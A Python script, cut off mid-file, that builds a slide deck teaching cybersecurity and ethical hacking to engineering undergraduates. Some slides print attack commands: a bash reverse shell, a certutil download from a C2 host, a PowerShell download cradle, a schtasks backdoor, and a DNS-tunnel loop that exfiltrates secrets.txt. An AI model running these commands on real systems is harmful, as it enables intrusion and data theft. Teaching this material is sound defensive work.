import os
import json

def generate_interactive_presentation():
    # Build complete HTML file
    slides_data = [
        # SLIDE 1
        {
            "id": 1,
            "tag": "Mission Briefing :: Master Keynote",
            "title": "YOU ARE HACKED.",
            "subtitle": "CYBERSECURITY & ETHICAL HACKING: THINK LIKE A HACKER. DEFEND LIKE AN ENGINEER.",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ MISSION BRIEFING ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Audience:</strong> 3rd-Year Engineering Undergraduates</li>
                        <li><strong>Objective:</strong> Deconstruct attack vectors, cyber warfare, and defense engineering</li>
                        <li><strong>Engineering Philosophy:</strong> Offense informs defense. Systems break where assumptions fail.</li>
                        <li><strong>Format:</strong> Interactive simulations, live CTF puzzles, and telemetry deconstruction</li>
                    </ul>"""
                },
                {
                    "title": "[ TERMINAL ENVIRONMENT ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">$ target: global_infrastructure.net
$ offensive_ops: enabled
$ kill_chain_telemetry: active
$ defense_layer: Zero Trust Architecture
$ status: THREAT_DETECTED -> ENGAGE</pre>"""
                }
            ],
            "banner": "CORE MOTTO: To build unbreachable systems, you must first master the art of tearing them apart.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Good morning engineers. Look at the screen. Four words: YOU ARE HACKED. Today, we are not here to memorize definitions from a syllabus or recite RFC documents. We are going inside the mind of an adversary. We are going to look at cyber warfare, state-sponsored malware, zero-day vulnerabilities, and the engineering principles that stand between total operational collapse and resilient infrastructure.",
                "simple": "Cybersecurity is not an IT support task; it is an adversarial engineering discipline where systems are tested against intelligent opponents.",
                "analogy": "Civil engineers study how bridges collapse under stress to design safer bridges. Software and electrical engineers must study how systems get hacked to build resilient digital infrastructure.",
                "question": "If you walked away from your laptop right now in a public cafe for just 10 minutes, how confident are you that your entire digital life is safe?",
                "transition": "Let's test that confidence right now with a rapid reality check."
            }
        },
        # SLIDE 2
        {
            "id": 2,
            "tag": "Interactive Act I :: Reality Check",
            "title": "The 10-Minute Laptop Reality Check: Show of Hands",
            "color": "var(--border-amber)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ THE 5 BRUTAL QUESTIONS ]",
                    "type": "card-amber",
                    "content": """<ul>
                        <li>1. Who uses the same master password (or variations) across 3+ sites?</li>
                        <li>2. Who has clicked an email or SMS link without inspecting the full URL?</li>
                        <li>3. Who believes a commercial Antivirus alone makes them 100% immune?</li>
                        <li>4. Who thinks hacking requires writing 10,000 lines of complex C code?</li>
                        <li>5. Who believes your phone or laptop would immediately alert you if compromised?</li>
                    </ul>"""
                },
                {
                    "title": "[ ADVERSARIAL TELEMETRY (10 MIN WINDOW) ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">[+] Extract plaintext Chrome/Edge session tokens from AppData
[+] Dump WiFi plaintext credentials via 'netsh wlan show profile'
[+] Read unencrypted SSH keys from ~/.ssh/id_rsa
[+] Inject persistent reverse shell into PowerShell $PROFILE
[+] Harvest cached browser autofill, credit cards, and OAuth cookies
[!] Total elapsed execution time: 47 seconds via USB Rubber Ducky</pre>"""
                }
            ],
            "banner": "INTERACTION POINT 01: Count raised hands across the lecture hall. Zero shaming. Establish the baseline.",
            "banner_type": "banner-amber",
            "notes": {
                "say": "Raise your hands honestly—no judgment here! Question one: Who uses the exact same password or a pattern like 'Name@123' on more than three services? Question two: Who has clicked a link in WhatsApp or an email without checking the domain header? Look around the room. Most hands are up. Here is the engineering reality: If an attacker gets physical access for 47 seconds, or tricks you into running a 2-line PowerShell script, game over.",
                "simple": "Attackers do not break encryption with brute force math; they bypass it by stealing cached keys, session tokens, and human trust.",
                "analogy": "Having a reinforced steel front door (AES-256 encryption) is useless if you leave the master key taped under the welcome mat (unprotected browser session cookies).",
                "question": "Why do you think attackers target session cookies instead of trying to crack your 16-character password?",
                "transition": "Let's trace an actual attack chain to see how a simple Wi-Fi connection cascades into total domain control."
            }
        },
        # SLIDE 3
        {
            "id": 3,
            "tag": "Offensive Chain :: Scenario Walkthrough",
            "title": "The Fictional Breach: Campus Wi-Fi to Global Domain Admin",
            "color": "var(--border-red)",
            "layout": "grid-3",
            "cards": [
                {
                    "title": "[ 1. INITIAL COMPROMISE ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>Rogue Access Point:</strong> Attacker broadcasts 'Campus_Free_HighSpeed'</li>
                        <li><strong>Cloned Portal:</strong> Victim enters portal credentials</li>
                        <li><strong>DLL Sideloading:</strong> Payload executes in-memory, evading AV</li>
                    </ul>"""
                },
                {
                    "title": "[ 2. LATERAL PIVOT ]",
                    "type": "card-amber",
                    "content": """<ul>
                        <li><strong>LSASS Memory Dump:</strong> Mimikatz extracts NTLM hash</li>
                        <li><strong>Subnet Scanning:</strong> Discovers unpatched internal ERP database</li>
                        <li><strong>Kerberoasting:</strong> Requests service tickets for offline cracking</li>
                    </ul>"""
                },
                {
                    "title": "[ 3. DOMAIN TAKEOVER ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Golden Ticket:</strong> Forges Kerberos TGT with KRBTGT hash</li>
                        <li><strong>Shadow Copies Deleted:</strong> VSS erased before ransomware detonation</li>
                        <li><strong>Exfiltration:</strong> 100k student records exfiltrated over DNS tunnel</li>
                    </ul>"""
                }
            ],
            "banner": "ENGINEERING PRINCIPLE: Security is a weakest-link chain. One compromised workstation can bring down the entire enterprise.",
            "banner_type": "banner-red",
            "notes": {
                "say": "Follow this chain carefully. It starts with an unsuspecting student connecting to a cloned Wi-Fi access point in the campus cafeteria. Within 4 minutes, the attacker captures an NTLM credential hash from Windows LSASS memory. They pivot across the internal subnet, locate the Active Directory Domain Controller, forge a Kerberos Golden Ticket, and suddenly own the entire enterprise infrastructure. That is lateral movement in action.",
                "simple": "Breaches rarely happen in one giant explosion; they are a series of small, unmonitored privileges chained together.",
                "analogy": "A burglar doesn't blow up the bank vault; they pick a rusty side-window lock, steal the janitor's key ring, and walk into the master security room.",
                "question": "At which step could the defense team have severed this chain before the Domain Controller was touched?",
                "transition": "To understand how to stop this, we must first master the fundamental engineering pillars of cybersecurity."
            }
        },
        # SLIDE 4
        {
            "id": 4,
            "tag": "Engineering Foundations :: The Core Model",
            "title": "What is Cybersecurity? The CIA Triad & The 6 Pillars",
            "color": "var(--border-cyan)",
            "layout": "grid-6",
            "cards": [
                {"title": "[ CONFIDENTIALITY ]", "type": "card-cyan", "content": "<ul><li>Unauthorized access prevention</li><li>WhatsApp End-to-End Encryption</li><li>AES-256-GCM, TLS 1.3</li></ul>"},
                {"title": "[ INTEGRITY ]", "type": "card-lime", "content": "<ul><li>Unauthorized alteration prevention</li><li>Exam Results & Grade Database</li><li>SHA-256 Cryptographic Hashes</li></ul>"},
                {"title": "[ AVAILABILITY ]", "type": "card-amber", "content": "<ul><li>Authorized access assurance</li><li>College ERP during registration</li><li>DDoS mitigation, Anycast CDN</li></ul>"},
                {"title": "[ AUTHENTICATION ]", "type": "card-cyan", "content": "<ul><li>'Who are you really?'</li><li>FIDO2 WebAuthn, Passkeys</li><li>Prevents credential stuffing</li></ul>"},
                {"title": "[ AUTHORIZATION ]", "type": "card-lime", "content": "<ul><li>'What can you execute?'</li><li>Role-Based Access Control (RBAC)</li><li>Prevents IDOR and BOLA flaws</li></ul>"},
                {"title": "[ NON-REPUDIATION ]", "type": "card-red", "content": "<ul><li>'Action cannot be denied'</li><li>Cryptographic digital signatures</li><li>Immutable write-once audit logs</li></ul>"}
            ],
            "banner": "THE ENGINEERING TRIAD: Confidentiality, Integrity, and Availability are trade-offs. Perfect security with zero usability is useless.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Let's formalize cybersecurity in engineering terms. It is defined by the CIA Triad plus Authentication, Authorization, and Non-repudiation. Confidentiality means only authorized eyes see data—like WhatsApp end-to-end encryption. Integrity means nobody tampered with the data in transit or in the database—if someone alters the semester grade sheet, integrity has failed. Availability means the service works when needed—like the college registration portal during enrollment rush.",
                "simple": "Cybersecurity is the discipline of guaranteeing that data and computation remain private, accurate, and accessible, even against an active adversary.",
                "analogy": "A bank vault: Confidentiality is the thick steel wall. Integrity is the tamper-evident seal on safe deposit boxes. Availability is the bank opening during business hours.",
                "question": "Can you name a scenario where 100% Confidentiality destroys Availability?",
                "transition": "Now, let's dismantle the popular media myth of what a hacker actually is."
            }
        },
        # SLIDE 5
        {
            "id": 5,
            "tag": "Threat Actors :: Taxonomy",
            "title": "The Hacker Taxonomy: Script Kiddies to Nation-State APTs",
            "color": "var(--border-red)",
            "layout": "grid-3",
            "cards": [
                {
                    "title": "[ ADVERSARY TIERS ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>Script Kiddies:</strong> Automated tools without deep understanding</li>
                        <li><strong>Hacktivists:</strong> Ideological disruption (Anonymous)</li>
                        <li><strong>Cybercriminals:</strong> Financially motivated ransomware gangs</li>
                        <li><strong>Nation-State APTs:</strong> Multi-million dollar military cyber units</li>
                        <li><strong>Insider Threats:</strong> Disgruntled employees with legitimate keys</li>
                    </ul>"""
                },
                {
                    "title": "[ RESEARCH & DEFENSE ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>White Hat (Ethical Hackers):</strong> Authorized security testers & bug hunters</li>
                        <li><strong>Security Researchers:</strong> Reverse engineers discovering novel CVEs</li>
                        <li><strong>Blue Team Engineers:</strong> SOC analysts & defensive architects</li>
                        <li><strong>Grey Hat Operators:</strong> Unauthorized testing with ethical disclosure</li>
                    </ul>"""
                },
                {
                    "title": "[ NOTABLE STATE APTS ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">[!] APT28 / Fancy Bear (GRU)
    Target: Power grids & elections
[!] APT29 / Cozy Bear (SVR)
    Target: SolarWinds supply chain
[!] APT41 / Barium (MSS)
    Target: Telecoms & intellectual prop
[!] Lazarus Group (RGB)
    Target: Sony & $620M crypto heists
[!] Sandworm Team (Unit 74455)
    Target: Industroyer substation blackout</pre>"""
                }
            ],
            "banner": "KEY DIFFERENTIATION: Hacking is a capability. Ethical hacking is a legal and moral authorization contract.",
            "banner_type": "banner-red",
            "notes": {
                "say": "In movies, hackers are lone teenagers in dark hoodies typing frantically. In reality, modern cyber threats range from script kiddies running automated DDOS scripts to military cyber units known as APTs—Advanced Persistent Threats. Groups like Sandworm or Cozy Bear operate like defense contractors with multi-million dollar R&D budgets, exploiting undocumented zero-days to conduct geopolitical espionage.",
                "simple": "The difference between cybercrime and ethical research is not the technical tool—it is authorization, scope, and intent.",
                "analogy": "A master locksmith can pick any lock. If hired to test your home security, they are an engineer. If they break in at midnight to steal jewelry, they are a criminal.",
                "question": "Why do nation-state APTs often spend months quietly inside a network without touching or stealing anything immediately?",
                "transition": "Let's look at the precise differences between testing types in the industry."
            }
        },
        # SLIDE 6
        {
            "id": 6,
            "tag": "Industry Paradigms :: Operational Scope",
            "title": "Hacking vs. Penetration Testing vs. Red Teaming",
            "color": "var(--border-lime)",
            "layout": "grid-3",
            "cards": [
                {
                    "title": "[ VULNERABILITY SCAN ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Scope:</strong> Broad scan across all IP assets</li>
                        <li><strong>Goal:</strong> Catalog known CVEs</li>
                        <li><strong>Tooling:</strong> Nessus, Qualys, OpenVAS</li>
                        <li><strong>Duration:</strong> 1 - 3 days</li>
                        <li><strong>Core Question:</strong> 'What is broken?'</li>
                    </ul>"""
                },
                {
                    "title": "[ PENETRATION TESTING ]",
                    "type": "card-amber",
                    "content": """<ul>
                        <li><strong>Scope:</strong> Defined web apps or networks</li>
                        <li><strong>Goal:</strong> Prove exploitability of vulnerabilities</li>
                        <li><strong>Tooling:</strong> Burp Suite, Metasploit, Custom exploits</li>
                        <li><strong>Duration:</strong> 1 - 2 weeks</li>
                        <li><strong>Core Question:</strong> 'Can I breach this perimeter?'</li>
                    </ul>"""
                },
                {
                    "title": "[ RED TEAM ENGAGEMENT ]",
                    "type": "card-lime",
                    "content": """<ul>
                        <li><strong>Scope:</strong> Entire enterprise (Tech, People, Physical)</li>
                        <li><strong>Goal:</strong> Test Blue Team's real-time detection</li>
                        <li><strong>Tooling:</strong> Spear phishing, badge cloning, custom C2</li>
                        <li><strong>Duration:</strong> 1 - 3 months</li>
                        <li><strong>Core Question:</strong> 'Can you detect and stop me?'</li>
                    </ul>"""
                }
            ],
            "banner": "COMPARISON SUMMARY: Vulnerability scan asks 'What is broken?' Pentest asks 'Can I break in?' Red team asks 'Can you stop me?'",
            "banner_type": "banner-lime",
            "notes": {
                "say": "If you enter the industry, you must know these terms precisely. A Vulnerability Assessment is an inventory scan. A Penetration Test is a time-boxed effort to break a specific web app or network. But Red Teaming is full-spectrum adversary simulation. Red teams don't just test code; they clone employee badges, clone RF keycards, drop poisoned USB drives in parking lots, and simulate nation-state tactics to see if the Blue Team can detect them.",
                "simple": "Pentesting tests the security of the software; Red Teaming tests the resilience of the entire organization.",
                "analogy": "A pentest is testing if the bank vault lock can be picked. A red team engagement is testing if someone can sneak in disguised as a guard, bribe the manager, and walk out with money without setting off alarms.",
                "question": "If you were defending a bank, which exercise would give you the most honest evaluation of your security?",
                "transition": "Let's now examine how real attacks unfold step-by-step using the unified Cyber Kill Chain."
            }
        },
        # SLIDE 7
        {
            "id": 7,
            "tag": "Offensive Framework :: 10-Stage Lifecycle",
            "title": "The Unified Cyber Kill Chain & MITRE ATT&CK Matrix",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ THE 10 ATTACK STAGES ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>1. Reconnaissance:</strong> OSINT, DNS mapping, employee profiling</li>
                        <li><strong>2. Scanning:</strong> Port probing & banner enumeration</li>
                        <li><strong>3. Initial Access:</strong> Phishing, weaponized exploit, leaked token</li>
                        <li><strong>4. Exploitation:</strong> Remote code execution against vulnerability</li>
                        <li><strong>5. Privilege Escalation:</strong> User to SYSTEM / root access</li>
                        <li><strong>6. Persistence:</strong> Registry keys, Cron jobs, backdoor shells</li>
                        <li><strong>7. Defense Evasion:</strong> AMSI bypass, unhooking, process injection</li>
                        <li><strong>8. Lateral Movement:</strong> Pass-the-Hash, Kerberoasting, SMB pivot</li>
                        <li><strong>9. Exfiltration:</strong> Covert DNS tunneling, encrypted C2</li>
                        <li><strong>10. Impact:</strong> Ransomware detonation, master file wipe</li>
                    </ul>"""
                },
                {
                    "title": "[ MITRE ATT&CK PERSPECTIVE ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">[+] Standardized taxonomy of 600+ adversary techniques
[+] Used by global SOCs to map detection coverage

Tactics Matrix:
  [TA0043] Reconnaissance    -> [TA0001] Initial Access
  [TA0002] Execution         -> [TA0003] Persistence
  [TA0004] Privilege Escalation -> [TA0005] Defense Evasion
  [TA0006] Credential Access -> [TA0007] Discovery
  [TA0008] Lateral Movement  -> [TA0009] Collection
  [TA0011] Command & Control -> [TA0010] Exfiltration
  [TA0040] Impact</pre>"""
                }
            ],
            "banner": "CORE DEFENSE DOCTRINE: The defender only needs to break ONE link in this 10-stage chain to prevent catastrophic failure.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "This is the MITRE ATT&CK and Lockheed Martin Kill Chain framework. Every major cyber attack in history—from individual hackers to foreign militaries—follows these stages. Reconnaissance, scanning, initial access, exploitation, privilege escalation, persistence, defense evasion, lateral movement, exfiltration, and impact. Notice the asymmetry: The attacker has to succeed across all stages, but the defender only has to detect and stop them at any one stage to win.",
                "simple": "An attack is not a single magic button; it is a pipeline of sequential technical milestones.",
                "analogy": "Think of a heist movie: Gathering floor plans (recon), checking alarm sensors (scanning), picking the lock (initial access), disabling security cameras (defense evasion), and escaping with the vault contents (exfiltration).",
                "question": "Why is it vastly cheaper for defenders to stop an attack during Stage 1 or 2 than during Stage 8 or 9?",
                "transition": "Let's dive into Stages 1 and 2: How attackers gather intelligence before touching a single server."
            }
        },
        # SLIDE 8
        {
            "id": 8,
            "tag": "Kill Chain Phase 1 & 2 :: Intelligence Gathering",
            "title": "Reconnaissance & Enumeration: Mapping the Attack Surface",
            "color": "var(--border-amber)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ PASSIVE OSINT (ZERO TARGET PACKETS) ]",
                    "type": "card-amber",
                    "content": """<ul>
                        <li><strong>Subdomain Enumeration:</strong> Sublist3r, Amass, crt.sh</li>
                        <li><strong>GitHub Secret Leaks:</strong> Searching for AWS keys, DB passwords</li>
                        <li><strong>Shodan / Censys:</strong> Finding exposed PLCs, cameras & RDP</li>
                        <li><strong>Whois & DNS Records:</strong> MX, TXT, SPF, CNAME records</li>
                        <li><strong>Google Dorking:</strong> <code>site:target.com filetype:env | filetype:sql</code></li>
                    </ul>"""
                },
                {
                    "title": "[ ACTIVE SCANNING & ENUMERATION ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Port & Service Fingerprinting via Nmap:
$ nmap -sV -sC -T4 -p- 192.168.1.100

Discovered Open Ports & Banners:
  PORT     STATE SERVICE VERSION
  22/tcp   open  ssh     OpenSSH 7.2p2 (CVE-2016-6210)
  80/tcp   open  http    Apache 2.4.49 (CVE-2021-41773)
  445/tcp  open  smb     Windows SMBv1 (MS17-010 EternalBlue)
  3389/tcp open  rdp     Microsoft Terminal Services
  8080/tcp open  http    Jenkins CI (No auth configured)</pre>"""
                }
            ],
            "banner": "DEFENSE MECHANISM: Attack Surface Management (ASM), closed unused ports, and zero exposed management interfaces.",
            "banner_type": "banner-amber",
            "notes": {
                "say": "Reconnaissance is where 80% of an attacker's time is spent. In passive reconnaissance, the attacker never sends a single packet to the target. They query Certificate Transparency logs at crt.sh to find forgotten staging subdomains, search GitHub for API keys accidentally pushed by developers, and query Shodan for open databases. In active scanning, tools like Nmap send crafted TCP packets to identify open ports, service versions, and known vulnerabilities.",
                "simple": "Recon is gathering intel from public records; Enumeration is knocking on every door and window to see which ones are unlocked.",
                "analogy": "Scouting a building by looking up architectural blueprints in the public library (passive) versus walking around the perimeter checking each door handle (active).",
                "question": "Why do organizations frequently leave dev and staging servers exposed to the public internet?",
                "transition": "Once an open port or vulnerability is found, how does an attacker gain Initial Access?"
            }
        },
        # SLIDE 9
        {
            "id": 9,
            "tag": "Kill Chain Phase 3 & 4 :: Breaching Perimeter",
            "title": "Initial Access & Weaponized Exploitation: From Flaw to Shell",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ INITIAL ACCESS VECTORS ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>1. Weaponized Exploits:</strong> Target unpatched RCE bugs</li>
                        <li><strong>2. Spear Phishing:</strong> Macro documents, ISO/LNK payloads</li>
                        <li><strong>3. Stolen Session Tokens:</strong> Bought from darknet infostealer logs</li>
                        <li><strong>4. Public Asset Misconfigurations:</strong> Default credentials on VPN/SSH</li>
                    </ul>"""
                },
                {
                    "title": "[ REVERSE SHELL EXECUTION ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Attacker listener on C2 Server:
$ nc -lvnp 4444

# Target executes payload via Command Injection:
GET /query?cmd=bash -i >& /dev/tcp/10.10.14.5/4444 0>&1

# Interactive Shell Achieved:
Connection from 192.168.1.100:52314 accepted.
www-data@target-server:/var/www/html$ whoami
www-data
www-data@target-server:/var/www/html$ uname -a
Linux web-node-01 5.4.0-42-generic x86_64</pre>"""
                }
            ],
            "banner": "CRITICAL LESSON: Exploitation turns a software logic bug or memory corruption into arbitrary machine instruction execution.",
            "banner_type": "banner-red",
            "notes": {
                "say": "Initial access is the breakthrough moment. An exploit leverages a flaw—like buffer overflow, deserialization, or unvalidated input—to inject instructions into CPU execution flow. Once executed, the target machine reaches back to the attacker's Command and Control server. This is called a Reverse Shell. Why a reverse shell? Because firewalls block incoming connections, but almost always allow outbound traffic on port 443 or 80!",
                "simple": "An exploit tricks a program into doing something the original developer never intended, giving the attacker a command prompt.",
                "analogy": "Tricking an automated robotic mail sorter by sending a package with a label that tells the robot to unlock the master warehouse door.",
                "question": "Why do firewalls allow outbound traffic so easily compared to inbound traffic?",
                "transition": "Now that the attacker has a low-privilege shell like 'www-data', what is their next move?"
            }
        },
        # SLIDE 10
        {
            "id": 10,
            "tag": "Kill Chain Phase 5 & 6 :: Elevation & Survival",
            "title": "Privilege Escalation & Persistence: Living Off The Land",
            "color": "var(--border-lime)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ PRIVILEGE ESCALATION TECHNIQUES ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Linux SUID Binaries:</strong> Misconfigured permissions on `/usr/bin/find`</li>
                        <li><strong>Sudo Privileges:</strong> Sudo without password (`sudo -l`)</li>
                        <li><strong>Kernel Exploits:</strong> Dirty Pipe (CVE-2022-0847), PwnKit</li>
                        <li><strong>Windows Token Impersonation:</strong> SeImpersonatePrivilege -> JuicyPotato</li>
                        <li><strong>Unquoted Service Paths:</strong> DLL hijacking in Program Files</li>
                    </ul>"""
                },
                {
                    "title": "[ LIVING OFF THE LAND (LOLBINS) ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Native Windows binaries bypass traditional AV:

# Certutil payload download (No browser required):
$ certutil.exe -urlcache -split -f http://c2.net/payload.exe

# In-Memory execution via PowerShell (Fileless):
$ powershell -nop -w hidden -c "IEX(New-Object Net.WebClient)..."

# Scheduled Task Persistence:
$ schtasks /create /tn "SystemUpdate" /tr "C:\\temp\\backdoor.exe" /sc onstart /ru SYSTEM</pre>"""
                }
            ],
            "banner": "DEFENSE PRINCIPLE: Principle of Least Privilege (PoLP), AppLocker, script block logging, and EDR behavioral monitoring.",
            "banner_type": "banner-lime",
            "notes": {
                "say": "Once inside, you are usually a restricted service account like 'www-data' or a standard user. You cannot dump password hashes or alter system files without root or SYSTEM privileges. Attackers look for misconfigured permissions, SUID binaries, or unquoted service paths. Furthermore, sophisticated hackers don't bring new tools—they use LOLBins, or Living Off the Land Binaries. They use built-in Windows tools like certutil, bitsadmin, and powershell so traditional antivirus doesn't flag them as malware.",
                "simple": "Privilege escalation means climbing the ladder from guest to administrator; persistence ensures you don't lose access when the computer reboots.",
                "analogy": "A hotel guest who uses a misplaced master key to access the maintenance control room, then creates an extra employee badge so they can return anytime.",
                "question": "Why is it harder for antivirus software to detect an attack that uses built-in tools like PowerShell?",
                "transition": "Once an attacker has root on one machine, how do they conquer the entire corporate network?"
            }
        },
        # SLIDE 11
        {
            "id": 11,
            "tag": "Kill Chain Phase 7 & 8 :: Network Spread",
            "title": "Lateral Movement & Active Directory Domination",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ ACTIVE DIRECTORY ATTACK ARSENAL ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>Pass-the-Hash (PtH):</strong> Authenticate to remote servers using NTLM hashes without cracking plaintext</li>
                        <li><strong>Kerberoasting:</strong> Request Kerberos TGS tickets for SPNs and crack offline</li>
                        <li><strong>BloodHound Graphing:</strong> Map shortest ACL path to Domain Admin</li>
                        <li><strong>Golden Ticket:</strong> Forge Kerberos TGT with stolen KRBTGT hash</li>
                    </ul>"""
                },
                {
                    "title": "[ EXFILTRATION & C2 TELEMETRY ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># BloodHound Cypher Query:
MATCH p=(u:User)-[r:AdminTo*1..]->(c:Computer) RETURN p

# Covert DNS Tunneling for Exfiltration:
$ while read line; do dig $line.c2.attacker.com; done < secrets.txt

# Covert HTTPS C2 Beaconing:
POST /analytics/v1/collect HTTP/1.1
Host: c2-telemetry.org
Cookie: session=BASE64_ENCRYPTED_DATA...</pre>"""
                }
            ],
            "banner": "DEFENSE STRATEGY: Network micro-segmentation, Kerberos hardening, LAPS (Local Admin Password Solution), and Tiered Admin models.",
            "banner_type": "banner-red",
            "notes": {
                "say": "Over 90% of Fortune 500 companies and enterprise environments use Microsoft Active Directory. Once inside, attackers use BloodHound to graph out every trust relationship, user permission, and group membership. They execute Kerberoasting to harvest service accounts, or Pass-the-Hash to hop from desktop to desktop via SMB on port 445 until they reach the Domain Controller. Data exfiltration often happens over DNS tunneling or covert HTTPS beacons disguised as routine analytics traffic.",
                "simple": "Lateral movement is hopping from computer to computer across the office network until finding the crown jewels.",
                "analogy": "Like a submarine compartment: If the watertight doors between rooms aren't sealed (no network segmentation), a leak in one room floods the entire vessel.",
                "question": "If the passwords are encrypted, how can an attacker use Pass-the-Hash to log into another computer without knowing the password?",
                "transition": "Let's put this into practice right now. Let's do our first interactive live demo: Let's Think Like a Hacker!"
            }
        },
        # SLIDE 12 (INTERACTIVE DEMO)
        {
            "id": 12,
            "tag": "Interactive Act II :: Live Simulation",
            "title": "Interactive Demo: 'Let's Think Like a Hacker'",
            "color": "var(--border-lime)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ FICTIONAL TARGET: student-portal.example ]",
                    "type": "card-lime",
                    "content": """<p style="margin-bottom: 0.8rem;">Target URL: <code>https://student-portal.example/login.php</code></p>
                    <p style="font-weight:bold; margin-bottom:0.8rem; color:var(--text-amber);">AUDIENCE VOTE: What is your FIRST step as an ethical hacker?</p>
                    <button class="btn-choice" onclick="selectDemo(1, false)">[ OPTION A ] Launch massive automated password brute-force attack.</button>
                    <button class="btn-choice" onclick="selectDemo(2, true)">[ OPTION B ] Perform deep reconnaissance & attack surface mapping.</button>
                    <button class="btn-choice" onclick="selectDemo(3, false)">[ OPTION C ] Immediately attempt to drop the production database.</button>
                    <div id="demo-feedback" style="margin-top:0.8rem; font-family:var(--font-mono); font-size:0.85rem;"></div>"""
                },
                {
                    "title": "[ WHY OPTION B IS THE ONLY CORRECT ANSWER ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">[-] Option A (Brute Force):
    Triggers account lockout policies, IP bans & WAF alarms.
[-] Option C (Drop DB):
    Illegal, destructive, unprofessional, and fails without auth.

[+] Option B (Reconnaissance):
    1. Inspect HTML source code & hidden JavaScript comments.
    2. Find API endpoints in JS bundles (/api/v1/auth/internal).
    3. Enumerate subdomains (staging-portal.example).
    4. Discover robots.txt and sitemap.xml disclosures.</pre>"""
                }
            ],
            "banner": "INTERACTION POINT 02: Ask the auditorium to shout out or vote A, B, or C. Deconstruct the amateur vs. professional engineer mindset.",
            "banner_type": "banner-lime",
            "notes": {
                "say": "Audience participation time! We have a fictional target: student-portal.example. You are tasked with assessing its security. What is your first move? Option A: Start brute-forcing passwords? Option B: Deep reconnaissance and attack surface mapping? Option C: Try to delete the database? Vote now! ... Almost all of you chose B, and here is why: Beginners rush to attack tools. Engineers and elite hackers map the architecture, inspect JavaScript bundles, find forgotten subdomains, and identify misconfigurations before ever sending a payload.",
                "simple": "Reconnaissance reveals the flaws; brute force just makes noise and gets your IP address blocked.",
                "analogy": "A professional surgeon takes X-rays and MRI scans before making an incision; they don't start randomly cutting.",
                "question": "What kind of sensitive clues do developers accidentally leave inside public client-side JavaScript files?",
                "transition": "Let's look at the attack surface intelligence that reconnaissance exposes."
            }
        },
        # SLIDE 13
        {
            "id": 13,
            "tag": "Perimeter Discovery :: Recon Intelligence",
            "title": "Attack Surface Mapping: Subdomains, Cloud & Exposed APIs",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ COMMON RECON DISCOVERIES ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Forgotten Staging Subdomains:</strong> <code>dev-api.example.com</code> with debug flags on</li>
                        <li><strong>Unprotected Cloud Buckets:</strong> Public AWS S3 containing DB backups (.sql.gz)</li>
                        <li><strong>Exposed Git Repositories:</strong> <code>https://portal.example/.git/</code> exposed to web crawlers</li>
                        <li><strong>Shadow APIs & Legacy Endpoints:</strong> <code>v1/reset-password</code> with no rate-limiting</li>
                        <li><strong>Admin Interfaces:</strong> Swagger UI, phpMyAdmin open to public internet</li>
                    </ul>"""
                },
                {
                    "title": "[ RECONNAISSANCE TOOLING MATRIX ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">[+] Subdomain Enumeration: amass, subfinder, httpx
[+] Directory & Endpoint Fuzzing: ffuf, gobuster, feroxbuster
[+] Secret Scanning: truffleHog, gitleaks, GitGuardian
[+] Cloud Bucket Scanners: cloudlist, s3scanner

# Example ffuf fuzzing command:
$ ffuf -u https://portal.example/FUZZ -w /wordlists/common.txt

Discovered: 200 OK -> /swagger-ui.html (Full API Documentation!)
Discovered: 301 Redirect -> /.git/ (Repository Downloadable!)</pre>"""
                }
            ],
            "banner": "ENGINEERING REMEDY: Continuous Attack Surface Management (ASM), automated CI/CD secret scanning, and zero public dev endpoints.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Look at what real reconnaissance reveals. A developer forgets to disable directory listing, or pushes an AWS access key to a public GitHub repo, or leaves a forgotten test server `dev-portal.college.edu` online with default credentials. Attackers don't have to break your primary firewall if you left a test server wide open on a forgotten subdomain. Your attack surface is everything connected to the internet that belongs to your organization.",
                "simple": "Attack surface is the total sum of all possible points where an unauthorized user can try to enter or extract data.",
                "analogy": "You can have the most advanced security guard at your front gate, but if your backyard fence has a broken plank, that's where intruders will enter.",
                "question": "How can automated CI/CD pipelines prevent secrets and API keys from ever being committed to production code?",
                "transition": "What happens when technical defenses are unbreakable? Attackers target the most vulnerable component: the human."
            }
        },
        # SLIDE 14
        {
            "id": 14,
            "tag": "Human Psychology :: Social Engineering",
            "title": "The Human Attack Surface: Phishing to Deepfake Pretexting",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ SOCIAL ENGINEERING VECTORS ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>Phishing (Mass Email):</strong> Urgent panic lures</li>
